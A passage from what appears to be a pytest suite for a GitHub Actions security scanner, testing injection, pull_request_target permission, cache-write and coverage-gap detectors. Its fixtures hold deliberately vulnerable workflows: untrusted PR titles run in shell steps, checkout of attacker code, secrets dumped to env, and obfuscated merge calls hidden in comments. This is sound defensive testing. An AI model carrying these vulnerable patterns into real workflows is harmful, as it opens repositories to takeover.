        "      - run: echo ${{ github.event.issue.title }}\n"
        "matrix: [a, b\n",
        encoding="utf-8",
    )
    (wf_dir / "clean.yml").write_text(
        "on: push\n"
        "jobs:\n"
        "  noop:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo hi\n",
        encoding="utf-8",
    )

    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(tmp_path)],
        capture_output=True, text=True, check=True,
    )
    data = json.loads(result.stdout)

    gaps = data.get("scan_incomplete", [])
    gap_files = {g["workflow_file"] for g in gaps}
    assert ".github/workflows/broken.yml" in gap_files, (
        "unparseable workflow must be recorded in scan_incomplete, not omitted"
    )
    # A parseable file must NOT be flagged as a gap (no false coverage gaps).
    assert ".github/workflows/clean.yml" not in gap_files
    # The reason must say it wasn't scanned, so a reader can't read it as clean.
    broken_gap = next(
        g for g in gaps if g["workflow_file"].endswith("broken.yml")
    )
    assert "parse" in broken_gap["reason"].lower()
    # "scanned" counts discovered files including the unscannable one — which
    # is exactly why the gap surface (not the count) is what proves coverage.
    assert data["scanned_workflows"] == 2
    # The key is always present (empty list when every file parsed) so
    # report.py can rely on it.
    assert "scan_incomplete" in data


# -----------------------------------------------------------------------------
# Per-detector positive+negative coverage for detectors that previously had
# only incidental positive coverage (fired via another pattern's fixture) and
# no false-positive guard: P5.5, P8.4, P14.18. Constructed in a tmp dir so the
# intent is self-documenting and independent of the shared-corpus manifest.
# -----------------------------------------------------------------------------

_MINIMAL_JOB = (
    "jobs:\n"
    "  build:\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - run: echo hi\n"
)


def test_non_mapping_yaml_is_a_coverage_gap_not_clean(tmp_path: Path) -> None:
    """A workflow file that is valid YAML but NOT a top-level mapping (a list or
    scalar) can't be evaluated by any YAML-based detector (they all bail on
    `not isinstance(doc, dict)`). It must be recorded as a coverage gap in
    `scan_incomplete`, never reported as scanned-clean — that silent false-clean
    is the cardinal sin for a security scanner."""
    _write_workflow(tmp_path, "list.yml", "- a\n- b\n")           # top-level list
    _write_workflow(tmp_path, "scalar.yml", "just a string\n")     # top-level scalar
    _write_workflow(tmp_path, "ok.yml", "on: push\njobs:\n  b:\n    runs-on: x\n")
    data = _scan_dir(tmp_path)
    gapped = {
        e.get("workflow_file", "").rsplit("/", 1)[-1]
        for e in data.get("scan_incomplete", [])
    }
    assert "list.yml" in gapped, "top-level-list workflow not flagged as a coverage gap"
    assert "scalar.yml" in gapped, "top-level-scalar workflow not flagged as a coverage gap"
    assert "ok.yml" not in gapped, "a valid mapping must not be flagged as a gap"


def test_p1418_fires_on_pr_write_under_untrusted_trigger_not_safe(tmp_path: Path) -> None:
    """P14.18 — `pull-requests: write` under an untrusted trigger
    (`pull_request_target`) fires; the same write under a safe trigger
    (`push`) does not."""
    danger = (
        "on: pull_request_target\n"
        "permissions:\n"
        "  pull-requests: write\n"
        + _MINIMAL_JOB
    )
    _write_workflow(tmp_path, "pr.yml", danger)
    assert "P14.18" in _patterns_for_file(_scan_dir(tmp_path), "pr.yml")

    safe_root = tmp_path / "safe"
    safe = danger.replace("on: pull_request_target\n", "on: push\n")
    _write_workflow(safe_root, "pr.yml", safe)
    assert "P14.18" not in _patterns_for_file(_scan_dir(safe_root), "pr.yml")


@pytest.mark.parametrize(
    "operation",
    [
        "github.rest.issues.addLabels({owner: context.repo.owner, repo: context.repo.repo, issue_number: context.issue.number, labels: ['triage']})",
        "github.rest.issues.createComment({owner: context.repo.owner, repo: context.repo.repo, issue_number: context.issue.number, body: 'Thanks'})",
    ],
)
def test_p1418_cosmetic_github_script_without_checkout_is_hygiene(
    tmp_path: Path, operation: str,
) -> None:
    """A base-code label/comment bot has no path to PR code or review bypass."""
    _write_workflow(
        tmp_path,
        "cosmetic.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  cosmetic:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
            %s
""" % operation,
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "MEDIUM"
    assert "cosmetic" in finding["attacker_scenario"].lower()
    assert "no checkout" in finding["evidence"].lower()
    assert "no pr-code execution" in finding["evidence"].lower()
    assert "no review/merge api" in finding["evidence"].lower()
    assert "workflow_run" not in finding["fix_guidance"]


@pytest.mark.parametrize(
    ("steps", "reason"),
    [
        (
            """      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test
""",
            "checks out attacker-head pr code",
        ),
        (
            """      - run: ${{ github.event.pull_request.title }}
""",
            "executes attacker-controlled pr text",
        ),
        (
            """      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.pulls.createReview({owner: context.repo.owner, repo: context.repo.repo, pull_number: context.issue.number, event: 'APPROVE'})
""",
            "review api",
        ),
        (
            """      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.pulls.merge({owner: context.repo.owner, repo: context.repo.repo, pull_number: context.issue.number})
""",
            "merge api",
        ),
    ],
)
def test_p1418_keeps_high_for_pr_code_and_review_merge_paths(
    tmp_path: Path, steps: str, reason: str,
) -> None:
    _write_workflow(
        tmp_path,
        "danger.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  danger:
    runs-on: ubuntu-latest
    steps:
""" + steps,
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"
    assert reason in finding["evidence"].lower()


@pytest.mark.parametrize(
    ("uses", "script", "reason"),
    [
        (
            "actions/github-script-evil@v1",
            "github.rest.issues.addLabels({labels: ['triage']})",
            "not limited to label/comment-only",
        ),
        (
            "actions/github-script@v7",
            """github.rest.issues.addLabels({labels: ['triage']})
eval('${{ github.event.pull_request.title }}')""",
            "executes attacker-controlled pr text",
        ),
        (
            "actions/github-script@v7",
            """github.rest.issues.addLabels({labels: ['triage']})
github['rest']['pulls']['merge']({pull_number: context.issue.number})""",
            "merge api",
        ),
    ],
)
def test_p1418_cosmetic_profile_fails_closed_on_unproved_script_shapes(
    tmp_path: Path, uses: str, script: str, reason: str,
) -> None:
    _write_workflow(
        tmp_path,
        "danger.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  danger:
    runs-on: ubuntu-latest
    steps:
      - uses: %s
        with:
          script: |
%s
""" % (uses, "\n".join(f"            {line}" for line in script.splitlines())),
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"
    assert reason in finding["evidence"].lower()


@pytest.mark.parametrize(
    "script",
    [
        """github.rest.issues.addLabels({
 // \"
})
github.rest.pulls['mer'+'ge']({})
// \"
})""",
        """github.rest.issues.addLabels({
 /* \" */
})
github.rest.pulls['mer'+'ge']({})
/* \" */
})""",
        """github.rest.issues.addLabels({
 <!-- \"
})
github.rest.pulls['mer'+'ge']({})
<!-- \"
})""",
        """github.rest.issues.addLabels({
 matcher: /\"/,
})
github.rest.pulls['mer'+'ge']({})
/\"/
})""",
    ],
    ids=("line-comment", "block-comment", "html-comment", "regex-literal"),
)
def test_p1418_comment_and_regex_quotes_cannot_hide_merge_calls(
    tmp_path: Path, script: str,
) -> None:
    """Unparsed JS shapes fail closed instead of desynchronising quote state."""
    _write_workflow(
        tmp_path,
        "danger.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  danger:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
%s
""" % "\n".join(f"            {line}" for line in script.splitlines()),
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"


def test_p1418_html_close_comment_cannot_hide_a_merge_call(
    tmp_path: Path,
) -> None:
    """A line-leading HTML close marker is a JavaScript line comment."""
    _write_workflow(
        tmp_path,
        "danger.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  danger:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.issues.addLabels({
            --> "
            })
            github.rest.pulls['mer'+'ge']({})
            --> ")
""",
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"


def test_p1418_bom_prefixed_html_close_comment_cannot_hide_a_merge_call(
    tmp_path: Path,
) -> None:
    """U+FEFF is JavaScript whitespace, so it may precede ``-->``."""
    bom = "\ufeff"
    _write_workflow(
        tmp_path,
        "danger.yml",
        """on: pull_request_target
permissions:
  pull-requests: write
jobs:
  danger:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.issues.addLabels({
            %s--> "
            })
            github.rest.pulls['mer'+'ge']({})
            %s--> ")
""" % (bom, bom),
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"


@pytest.mark.parametrize(
    "permissions",
    (
        "permissions: write-all\n",
        "jobs:\n  danger:\n    permissions: write-all\n",
    ),
    ids=("workflow", "job"),
)
def test_p1418_write_all_grants_pull_request_write(
    tmp_path: Path, permissions: str,
) -> None:
    jobs = (
        _MINIMAL_JOB
        if not permissions.startswith("jobs:")
        else "    runs-on: ubuntu-latest\n    steps:\n      - run: echo unsafe\n"
    )
    _write_workflow(
        tmp_path,
        "danger.yml",
        "on: pull_request_target\n" + permissions + jobs,
    )
    assert "P14.18" in _patterns_for_file(_scan_dir(tmp_path), "danger.yml")


def test_p1418_workflow_write_all_narrowed_at_job_is_silent(tmp_path: Path) -> None:
    _write_workflow(
        tmp_path,
        "narrowed.yml",
        """on: pull_request_target
permissions: write-all
jobs:
  narrowed:
    permissions:
      contents: read
    runs-on: ubuntu-latest
    steps:
      - run: echo safe
""",
    )
    assert "P14.18" not in _patterns_for_file(_scan_dir(tmp_path), "narrowed.yml")


def test_p1418_pull_request_write_all_is_not_an_untrusted_trigger(tmp_path: Path) -> None:
    _write_workflow(
        tmp_path,
        "pull-request.yml",
        "on: pull_request\npermissions: write-all\n" + _MINIMAL_JOB,
    )
    assert "P14.18" not in _patterns_for_file(_scan_dir(tmp_path), "pull-request.yml")


def test_p1418_classifies_only_the_job_that_owns_pr_write(tmp_path: Path) -> None:
    _write_workflow(
        tmp_path,
        "scoped.yml",
        """on: pull_request_target
jobs:
  cosmetic:
    permissions:
      pull-requests: write
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.issues.addLabels({labels: ['triage']})
  unrelated:
    permissions:
      contents: read
    runs-on: ubuntu-latest
    steps:
      - run: npm test
""",
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "MEDIUM"
    assert "cosmetic" in finding["attacker_scenario"].lower()


def test_p1418_reusable_job_with_pr_write_stays_high(tmp_path: Path) -> None:
    _write_workflow(
        tmp_path,
        "reusable.yml",
        """on: pull_request_target
jobs:
  privileged:
    permissions:
      pull-requests: write
    uses: ./.github/workflows/reusable-child.yml
  cosmetic-decoy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: |
            github.rest.issues.addLabels({labels: ['triage']})
""",
    )
    finding = next(
        f for f in _scan_dir(tmp_path)["findings"] if f["pattern"] == "P14.18"
    )
    assert finding["severity"] == "HIGH"
    assert "not limited to label/comment-only" in finding["evidence"].lower()


# -----------------------------------------------------------------------------
# Coverage failures: a scan that could not check what it claims to have checked
# must EXIT NON-ZERO, never emit a clean-looking result. Each test below is
# red-proven against the bug it covers.
# -----------------------------------------------------------------------------


def _catalog_copy(tmp_path: Path, mangle: tuple[str, str] | None = None) -> Path:
    """Copy the shipped catalog, optionally applying one substitution."""
    src = (_SKILL_DIR / "references" / "security-patterns.md").read_text(
        encoding="utf-8"
    )
    if mangle is not None:
        old, new = mangle
        assert old in src, f"mangle target not found in the catalog: {old!r}"
        src = src.replace(old, new, 1)
    dest = tmp_path / "catalog.md"
    dest.write_text(src, encoding="utf-8")
    return dest


def _scan_with_catalog(root: Path, catalog: Path):
    return subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(root),
         "--catalog", str(catalog), "--gh-impostor", "off"],
        capture_output=True, text=True,
    )


def test_mangled_correlation_id_is_a_loud_exit_not_a_dropped_chain(
    tmp_path: Path,
) -> None:
    """A one-character typo in a `correlation:` id used to `continue` past the
    entry with a log warning.

    The chain then simply never ran: no findings, no gap, and a report that
    said the repo was clean of a pattern nobody evaluated. The fixture below
    is a workflow that DOES trip P14.9, so a passing scan here would be an
    outright false negative. Strict load turns it into exit 1.
    """
    _write_workflow(tmp_path, "pwn.yml", (
        "on: pull_request_target\n"
        "jobs:\n"
        "  bench:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: make bench\n"
    ))
    # Sanity: the intact catalog finds the chain.
    good = _scan_with_catalog(tmp_path, _catalog_copy(tmp_path))
    assert good.returncode == 0
    assert "P14.9" in {f["pattern"] for f in json.loads(good.stdout)["findings"]}

    broken = _catalog_copy(
        tmp_path,
        ("correlation: untrusted-checkout-executes",
         "correlation: untrusted-checkout-execute"),   # typo: missing `s`
    )
    proc = _scan_with_catalog(tmp_path, broken)
    assert proc.returncode == 1, (
        "a catalog typo silently deleted a chain and the scan still exited 0"
    )
    assert "coverage" in proc.stderr.lower() or "broken" in proc.stderr.lower()
    assert "reinstall" in proc.stderr.lower()
    assert proc.stdout.strip() == "", "no findings JSON may be emitted"


def test_defective_metadata_block_is_a_loud_exit(tmp_path: Path) -> None:
    """Same contract for a METADATA block that fails to parse at all."""
    _write_workflow(tmp_path, "ok.yml", "on: push\njobs:\n  b:\n    runs-on: x\n")
    broken = _catalog_copy(tmp_path, ("detector: yaml-run-injection", "detector: nonsense"))
    proc = _scan_with_catalog(tmp_path, broken)
    assert proc.returncode == 1
    assert proc.stdout.strip() == ""


def test_scan_stamps_every_evaluated_catalog_pattern(tmp_path: Path) -> None:
    """The stamp verify_report.py checks against the ten-vector manifest."""
    _write_workflow(tmp_path, "ok.yml", "on: push\njobs:\n  b:\n    runs-on: x\n")
    data = _scan_dir(tmp_path)
    assert data["catalog_patterns_evaluated"] == sorted([
        "P14.7", "P14.9", "P14.10", "P14.11", "P14.14",
        "P14.15", "P14.18", "P14.19", "P14.24", "P14.25",
    ])


def test_glob_metacharacter_in_the_repo_path_does_not_hide_workflows(
    tmp_path: Path,
) -> None:
    """A repo checked out under a directory whose NAME contains a glob
    metacharacter — `/tmp/repo[1]/` — used to scan zero files and report clean.

    The root was interpolated straight into the glob pattern, so `[1]` was read
    as a character class and matched nothing. Every workflow became invisible
    with no error and no coverage gap: the worst possible failure for a
    security scanner. The root is a path, not a pattern, so it is escaped.
    """
    weird = tmp_path / "repo[1]"
    _write_workflow(weird, "ci.yml", (
        "on: pull_request_target\n"
        "jobs:\n"
        "  greet:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo ${{ github.event.pull_request.title }}\n"
    ))
    data = _scan_dir(weird)
    assert data["scanned_workflows"] == 1, "the workflow was not discovered"
    assert "P14.10" in {f["pattern"] for f in data["findings"]}


def test_undiscovered_workflows_are_a_coverage_failure(
    tmp_path: Path, monkeypatch,
) -> None:
    """Belt-and-braces for the class C2 belongs to: if discovery ever returns
    nothing while `.github/workflows/` plainly holds YAML, that is a broken
    scan, not an empty repo — exit 1, not a clean report."""
    scan_mod = load_scan()
    _write_workflow(tmp_path, "ci.yml", "on: push\njobs:\n  b:\n    runs-on: x\n")
    monkeypatch.setattr(scan_mod, "all_workflow_files", lambda root: [])
    catalog = scan_mod.load_catalog(
        _SKILL_DIR / "references" / "security-patterns.md"
    )
    with pytest.raises(scan_mod.CoverageError, match="not discovered"):
        scan_mod.scan(catalog, tmp_path)


@pytest.mark.parametrize(
    "make_dir, why",
    [
        (True, "an existing but empty .github/workflows directory"),
        (False, "a repo with no .github/workflows directory at all"),
    ],
)
def test_zero_workflows_is_refused_not_reported_clean(
    tmp_path: Path, make_dir: bool, why: str
) -> None:
    """A repo with no workflows has nothing to grade.

    Every chain check passes vacuously, the scored config facts hand a
    workflow-less tree 83.3/100, and the report renders ten green rows plus
    "the impostor check ran". Both shapes must exit 1 and emit no findings.
    """
    if make_dir:
        (tmp_path / ".github" / "workflows").mkdir(parents=True)
    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(tmp_path),
         "--gh-impostor", "off"],
        capture_output=True, text=True,
    )
    assert result.returncode == 1, f"{why} was reported as a clean scan"
    assert result.stdout.strip() == "", "a refused scan must emit no findings"


def test_gated_job_finding_names_the_gate(tmp_path: Path) -> None:
    """cal.com `pr.yml` shape: the cache-writing job is gated behind a
    trust-check output, and the report still read "a fork PR plants malware"
    without ever mentioning the gate.

    The gate is not a suppression — trust gates get bypassed — but the reader
    has to be able to see it to triage the finding.
    """
    _write_workflow(tmp_path, "pr.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: needs.trust-check.outputs.is-trusted == 'true'\n"
        "    steps:\n"
        "      - uses: actions/cache@v4\n"
        "        with:\n"
        "          path: node_modules\n"
        "          key: deps\n"
    ))
    data = _scan_dir(tmp_path)
    gated = [f for f in data["findings"] if f["pattern"] == "P14.7"]
    assert gated, "expected the P14.7 cache-write finding"
    assert "gate condition: needs.trust-check.outputs.is-trusted == 'true'" in (
        gated[0]["evidence"]
    ), f"the gate is missing from the evidence: {gated[0]['evidence']!r}"


def test_two_expressions_on_one_line_are_one_occurrence(tmp_path: Path) -> None:
    """sentry `frontend-snapshots.yml:66` shape: one `run:` line carrying two
    injectable expressions was emitted twice in the JSON.

    The renderer already collapsed them, but SKILL.md calls the JSON the source
    of truth — so ci-advisor and anything else binding to it counted the
    occurrence twice.
    """
    _write_workflow(tmp_path, "frontend-snapshots.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  snapshot:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "${{ github.event.pull_request.title }}'
        ' ${{ github.event.pull_request.body }}"\n'
    ))
    data = _scan_dir(tmp_path)
    keys = [(f["pattern"], f["workflow_file"], f["line"]) for f in data["findings"]]
    assert len(keys) == len(set(keys)), f"duplicate occurrences in the JSON: {keys}"
    assert [f["id"] for f in data["findings"]] == [
        f"f{i + 1}" for i in range(len(data["findings"]))
    ], "finding ids must stay contiguous after dedupe"


def test_line_anchored_finding_names_only_its_own_job(tmp_path: Path) -> None:
    """react shape: one injected line listed all 22 of the file's jobs as
    affected, contradicting the evidence's own single-job scope.

    A hit inside a job belongs to that job. A workflow-scope hit (the missing
    `permissions:` key, line 1) really does affect every job and keeps the
    whole list.
    """
    _write_workflow(tmp_path, "two_jobs.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "permissions:\n"
        "  pull-requests: write\n"
        "jobs:\n"
        "  innocent:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo hello\n'
        "  vulnerable:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "${{ github.event.pull_request.title }}"\n'
    ))
    data = _scan_dir(tmp_path)
    injections = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert len(injections) == 1
    assert injections[0]["affected_jobs"] == ["vulnerable"], (
        "a line-anchored hit must name the job that contains it, got "
        f"{injections[0]['affected_jobs']}"
    )
    workflow_scope = [f for f in data["findings"] if f["pattern"] == "P14.18"]
    assert workflow_scope, "expected the workflow-scope permissions finding"
    for f in workflow_scope:
        assert f["affected_jobs"] == ["innocent", "vulnerable"], (
            "a workflow-scope grant affects every job, got "
            f"{f['affected_jobs']}"
        )


def test_job_ranges_clip_at_the_next_job_not_past_it(tmp_path: Path) -> None:
    """The overlap clip (`end = min(end, next_start - 1)`) is load-bearing.

    A job value's end mark points at the first token of the NEXT job, so
    without the clip the boundary line belongs to two jobs at once and the
    first one listed wins — silently crediting a hit to the wrong job.
    """
    wf = tmp_path / "boundary.yml"
    wf.write_text(
        "on: push\n"
        "jobs:\n"
        "  first:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo one\n"
        "  second:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo two\n",
        encoding="utf-8",
    )
    ranges = scan.job_line_ranges(wf)
    assert [r[0] for r in ranges] == ["first", "second"]
    (_n1, s1, e1), (_n2, s2, e2) = ranges
    assert e1 < s2, f"job ranges overlap: {ranges}"
    # Line 7 is `  second:` — the boundary. It must credit `second`.
    assert scan.job_at_line(ranges, 7) == "second"
    assert scan.job_at_line(ranges, 6) == "first"


def test_the_last_job_ends_where_the_jobs_block_ends(tmp_path: Path) -> None:
    """A workflow-level key written AFTER `jobs:` used to fall inside the last
    job, because the last job was clipped at end-of-document rather than at
    the end of the `jobs:` node."""
    wf = tmp_path / "trailing.yml"
    wf.write_text(
        "on: push\n"
        "jobs:\n"
        "  only:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo one\n"
        "defaults:\n"
        "  run:\n"
        "    shell: bash\n",
        encoding="utf-8",
    )
    ranges = scan.job_line_ranges(wf)
    assert scan.job_at_line(ranges, 6) == "only"
    assert scan.job_at_line(ranges, 7) is None, (
        f"`defaults:` (line 7) is workflow-scope, not part of a job: {ranges}"
    )
    # And a jobs block that runs to EOF still owns its last line.
    wf2 = tmp_path / "eof.yml"
    wf2.write_text(
        "on: push\n"
        "jobs:\n"
        "  only:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo one",
        encoding="utf-8",
    )
    assert scan.job_at_line(scan.job_line_ranges(wf2), 6) == "only"


def test_uncomputable_job_ranges_are_a_sentinel_not_an_empty_list(
    tmp_path: Path,
) -> None:
    """"We could not compute the ranges" and "this line is workflow-scope" are
    different facts that rendered identically.

    An empty list meant both, so a workflow whose YAML would not compose
    stamped every finding with the whole job list and read as a deliberate
    "affects all jobs" claim. The uncomputable case now returns None, and the
    finding carries a note saying which one the reader is looking at.
    """
    broken = tmp_path / "broken.yml"
    broken.write_text("jobs: [not, a, mapping]\n", encoding="utf-8")
    assert scan.job_line_ranges(broken) is None

    no_jobs = tmp_path / "nojobs.yml"
    no_jobs.write_text("on: push\nname: x\n", encoding="utf-8")
    assert scan.job_line_ranges(no_jobs) == [], (
        "a workflow that declares no jobs is a real, computable answer"
    )


def test_a_finding_says_when_its_job_list_is_a_fallback(
    tmp_path: Path,
) -> None:
    """A workflow whose line marks cannot be composed still gets findings from
    the regex detectors; those findings must not claim workflow scope."""
    # P14.14 is purely lexical, so it still fires on a file YAML cannot
    # compose — which is exactly the state where job attribution is unknown.
    _write_workflow(tmp_path, "unparseable.yml", (
        "on: push\n"
        "jobs:\n"
        "  build:\n"
        "    env:\n"
        "      ALL: ${{ toJSON(secrets) }}\n"
        "\tbad-tab: here\n"
    ))
    data = _scan_dir(tmp_path)
    findings = [f for f in data["findings"]
                if f["workflow_file"].endswith("unparseable.yml")]
    assert findings, "the regex detectors still run on an uncomposable file"
    assert all("affected_jobs_note" in f for f in findings), (
        "a finding whose job list is a fallback must say so: "
        f"{[f.get('affected_jobs_note') for f in findings]}"
    )


def test_folded_scalar_dropped_match_degrades_coverage(tmp_path: Path) -> None:
    """next.js `upload_preview_tarballs.yml` shape: a folded (`run: >`) scalar
    whose template expression spans the fold.

    PyYAML collapses the fold, so the expression matches the parsed scalar but
    cannot be located in the raw file and the hit is dropped. That drop used to
    go to stderr only, while the report still claimed complete coverage.

    It lands in `dropped_matches`, its OWN channel — NOT in `scan_incomplete`.
    `scan_incomplete` means "this file could not be read or parsed", which
    makes every workflow-scoped config fact unmeasurable; this file parsed
    perfectly. Folding the two together demoted every fact of a healthy repo to
    unmeasured over one folded scalar and graded it 0.0/100.
    """
    _write_workflow(tmp_path, "upload_preview_tarballs.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  upload:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: >\n"
        '          echo "${{ github.event.pull_request.title\n'
        '          }}"\n'
    ))
    data = _scan_dir(tmp_path)
    dropped = data["dropped_matches"]
    assert any(
        d["workflow_file"].endswith("upload_preview_tarballs.yml")
        for d in dropped
    ), f"the dropped match was not recorded: {dropped}"
    assert data["scan_incomplete"] == [], (
        "a file that parsed fine is not an unreadable file — a dropped match "
        f"must not land in scan_incomplete: {data['scan_incomplete']}"
    )


def test_a_dropped_match_does_not_unmeasure_the_config_facts(
    tmp_path: Path,
) -> None:
    """One folded `run: >` scalar must not grade a correct repo 0.0/100.

    Dropped matches used to be appended to `scan_incomplete`, and
    `config_facts` reads a non-empty `scan_incomplete` as "some workflow could
    not be scanned, so no claim about EVERY workflow is measurable" — every
    workflow-scoped fact went `unmeasured`. The file parsed; its facts are
    real.
    """
    _write_workflow(tmp_path, "folded.yml", (
        "on: push\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: >\n"
        '          echo "${{ github.event.pull_request.title\n'
        '          }}"\n'
    ))
    data = _scan_dir(tmp_path)
    assert data["dropped_matches"], "expected the folded scalar to drop"
    score = data["security_score"]
    outcomes = {f["fact_id"]: f["outcome"] for f in score["facts"]}
    # The API-gated facts (branch protection, fork-PR approval policy,
    # whether a covering CODEOWNERS rule is enforced, and the three
    # push-access facts that read environments and secret lists) are
    # unmeasured in this offline scan by contract — that is disclosure, not
    # the regression this test guards. Everything that reads workflow YAML
    # must still resolve: a dropped match is one expression the scanner could
    # not anchor, not an unreadable file, and treating it as a scan gap would
    # take every universal fact down with it.
    api_gated = {"sec.required-checks.skippable", "sec.fork-approval.effective",
                 "sec.codeowners.workflows", "sec.environments.branch-restricted",
                 "sec.environments.approval-holds",
                 "sec.secrets.environment-scoped",
                 "sec.default-branch.review-required"}
    assert {fid for fid, out in outcomes.items()
            if out == "unmeasured"} <= api_gated, (
        f"a dropped match unmeasured the config facts: {outcomes}"
    )
    assert score["score"] not in (None, 0.0), (
        f"a dropped match zeroed the score: {score['score']}"
    )


_FOLDED_WF = (
    "on: push\n"
    "jobs:\n"
    "  build:\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - run: >\n"
    '          echo "${{ github.event.pull_request.title\n'
    '          }}"\n'
)


def test_a_dropped_match_path_is_never_absolute(tmp_path: Path) -> None:
    """The report is a shareable artifact; an absolute path leaks the
    operator's filesystem layout.

    The path is made repo-relative with `resolve().relative_to(root)`, which
    raises `ValueError` when the workflow really does resolve outside the root
    (a symlinked workflow directory). The fallback used to hand the raw
    absolute path straight through, so the one branch that needed the guard
    was the one branch that skipped it — both are pinned here.
    """
    _write_workflow(tmp_path, "folded.yml", _FOLDED_WF)
    data = _scan_dir(tmp_path)
    assert data["dropped_matches"]
    for d in data["dropped_matches"]:
        assert not d["workflow_file"].startswith("/"), (
            f"absolute path in a dropped-match entry: {d['workflow_file']}"
        )
    # The raising branch, exercised directly: `relative_to` cannot express
    # this one, and whatever the fallback returns must still not be absolute.
    outside = scan._repo_relative(
        "/somewhere/else/.github/workflows/x.yml", tmp_path)
    assert not outside.startswith("/"), outside
    assert outside.endswith(".github/workflows/x.yml"), outside


def test_alias_expanded_steps_are_recorded_not_silently_skipped(
    tmp_path: Path,
) -> None:
    """A YAML alias (`steps: *common`) expands into parsed steps that have no
    raw `run:` token of their own.

    Once the forward-only cursor runs past the file's last raw `run:` token,
    every remaining parsed run scalar is unanchorable — and used to be dropped
    with `continue`, no record, coverage rendered complete. Those steps were
    not scanned for injection sinks and the report has to say so.
    """
    _write_workflow(tmp_path, "aliased.yml", (
        "on: push\n"
        "x-common: &common\n"
        '  - run: echo "${{ github.event.issue.title }}"\n'
        "jobs:\n"
        "  a:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps: *common\n"
        "  b:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps: *common\n"
    ))
    data = _scan_dir(tmp_path)
    dropped = data["dropped_matches"]
    assert any(d["workflow_file"].endswith("aliased.yml") for d in dropped), (
        "an alias-expanded run: step went unscanned with no record: "
        f"{dropped}"
    )
    assert any("not scanned" in d["reason"].lower()
               or "NOT scanned" in d["reason"] for d in dropped), (
        f"the record does not say the step went unscanned: {dropped}"
    )


def test_dot_prefixed_workflow_is_scanned_not_refused(tmp_path: Path) -> None:
    """moby shape: `.github/workflows/.test.yml`.

    `glob`'s `*` will not match a leading dot, so discovery skipped the file
    while the coverage tripwire's directory listing saw it — every workflow in
    the repo went unreported behind a coverage refusal. The file must be
    scanned like any other workflow.
    """
    _write_workflow(tmp_path, ".test.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "${{ github.event.pull_request.title }}"\n'
    ))
    data = _scan_dir(tmp_path)
    assert data["scanned_workflows"] == 1, (
        "dot-prefixed workflow not discovered: "
        f"scanned_workflows={data['scanned_workflows']}"
    )
    assert "P14.10" in _patterns_for_file(data, ".test.yml")


def test_p147_silent_without_a_cache_step(tmp_path: Path) -> None:
    """P14.7 is a two-condition correlation, and BOTH legs need a negative.

    `pull_request_target` alone is not a finding in this catalog — that bare
    presence fact belongs to the scored config checks. Firing on it would turn
